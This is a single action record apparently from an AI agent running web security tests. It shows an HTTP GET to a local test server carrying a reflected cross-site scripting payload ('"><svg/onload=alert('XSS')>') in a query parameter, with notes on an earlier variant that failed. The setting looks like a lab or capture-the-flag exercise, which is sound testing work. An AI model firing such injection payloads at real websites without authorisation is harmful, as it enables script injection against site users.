# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; test svg/onload payload with regular parens (backtick version 500'd); check if response size or content differs from other payloads","directly_call_identifier":"svg_onload_xss_payload_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"onload","method":"GET","query-params":"name=\"\u003e\u003csvg/onload=alert('XSS')\u003e","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32847/page"}}
```

